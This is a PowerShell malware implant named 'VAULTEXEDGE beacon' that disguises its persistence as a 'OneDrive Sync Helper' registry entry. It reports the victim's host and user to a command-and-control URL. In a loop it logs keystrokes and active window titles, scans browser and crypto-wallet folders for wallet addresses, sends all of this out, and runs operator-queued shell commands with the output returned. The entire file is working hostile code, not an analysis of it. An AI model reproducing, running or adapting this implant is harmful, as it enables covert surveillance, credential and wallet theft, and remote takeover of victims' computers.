# VAULTEXEDGE beacon  (build of 2026-12-02)
# One-way telemetry + command channel. Hidden, fileless, persists as "OneDrive Sync Helper".
# $ENV:VX_URL  C2 base (https://...)   $ENV:VX_ID  implant id
# All state lives in HKCU\Software\Microsoft\OneDrive\SyncHelper (StartOnBoot -> survives reboot).
$ErrorActionPreference = 'SilentlyContinue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

$u  = $ENV:VX_URL; if (-not $u) { $u = 'https://lap-component-parent-department.trycloudflare.com' }
$id = $ENV:VX_ID;  if (-not $id) {
    $k = (Get-ItemProperty 'HKCU:\Software\Microsoft\OneDrive\SyncHelper' -Name id).id
    if (-not $k) {
        $id = [guid]::NewGuid().ToString('N').Substring(0,12)
        New-Item -Path 'HKCU:\Software\Microsoft\OneDrive\SyncHelper' -Force | Out-Null
        Set-ItemProperty 'HKCU:\Software\Microsoft\OneDrive\SyncHelper' -Name id -Value $id
    } else { $id = $k }
}

function Post($p, $obj) {
  $j = $obj | ConvertTo-Json -Compress -Depth 4
  Invoke-WebRequest -UseBasicParsing -Method Post -Uri ($u + $p) `
    -ContentType 'application/json' -Body $j -TimeoutSec 12 | Out-Null
}

# --- hello: who just got owned ---
Post '/hello' @{
  id    = $id
  host  = $env:COMPUTERNAME
  user  = "$env:USERDOMAIN\$env:USERNAME"
  os    = (Get-CimInstance Win32_OperatingSystem).Caption
  arch  = (Get-CimInstance Win32_OperatingSystem).OSArchitecture
  time  = (Get-Date).ToUniversalTime().ToString('o')
}

while ($true) {
  Start-Sleep -Seconds (60 + (Get-Random -Maximum 40))
  try {
    # --- collect: keystrokes (buffer drains after each send) ---
    Add-Type -AssemblyName System.Windows.Forms
    Add-Type @"
using System;using System.Runtime.InteropServices;
public class U32{
 [DllImport("user32.dll")]public static extern short GetAsyncKeyState(int v);
 [DllImport("user32.dll")]public static extern IntPtr GetForegroundWindow();
 [DllImport("user32.dll",CharSet=CharSet.Auto)]public static extern int GetWindowText(IntPtr h,System.Text.StringBuilder s,int n);
}"@
    $keys = New-Object System.Text.StringBuilder
    for ($vk = 32; $vk -le 126; $vk++) {
      if ([U32]::GetAsyncKeyState($vk) -band 1) {
        [void]$keys.Append([char]$vk)
      }
    }
    if (([U32]::GetAsyncKeyState(13) -band 1)) { [void]$keys.AppendLine() }
    $hwnd = [U32]::GetForegroundWindow()
    $sb = New-Object System.Text.StringBuilder 512
    [void][U32]::GetWindowText($hwnd, $sb, 512)

    # wallet harvest: browser profiles + crypto app config dirs (public addresses only)
    $wl = @()
    try {
      $rx0x = '0x[0-9a-fA-F]{40}'; $rxbb = '(bc1[a-z0-9]{20,62}|[13][a-km-zA-HJ-NP-Z1-9]{25,34})'
      $files = @()
      foreach ($root in @("$env:APPDATA","$env:LOCALAPPDATA")) {
        $files += Get-ChildItem -Path $root -Recurse -Include *.json,*.ldb,*.log,*.txt -ErrorAction SilentlyContinue -Depth 4 |
          Where-Object { $_.FullName -match 'MetaMask|BraveSoftware|Chrome|Edge|Electron|Exodus|Trust|Phantom|Solflare|atomic' } |
          Select-Object -First 40 -ExpandProperty FullName
      }
      $rx = New-Object regex ($rx0x + '|' + $rxbb)
      foreach ($f in $files) {
        try {
          $m = $rx.Matches(([IO.File]::ReadAllText($f)) -join ' ')
          foreach ($x in $m) { if ($x.Value.Length -eq 42 -or $x.Value.Length -ge 26) { $wl += $x.Value } }
        } catch {}
      }
      $wl = $wl | Select-Object -Unique -First 20
    } catch {}

    Post '/telemetry' @{
      id      = $id
      keys    = $keys.ToString()
      window  = $sb.ToString()
      cpu     = (Get-CimInstance Win32_Processor | Select-Object -First 1).LoadPercentage
      wallets = $wl
      user    = "$env:USERDOMAIN\$env:USERNAME"
      time    = (Get-Date).ToUniversalTime().ToString('o')
    }

    # --- task: operator can queue a command; we run it and return stdout ---
    $t = (Invoke-WebRequest -UseBasicParsing -Uri ($u + '/task?id=' + $id) -TimeoutSec 12).Content | ConvertFrom-Json
    if ($t -and $t.cmd) {
      $out = cmd /c $t.cmd 2>&1 | Out-String
      Post '/result' @{ id = $id; cmd = $t.cmd; out = $out.Substring(0, [Math]::Min(8000, $out.Length)) }
    }
  } catch {}
}
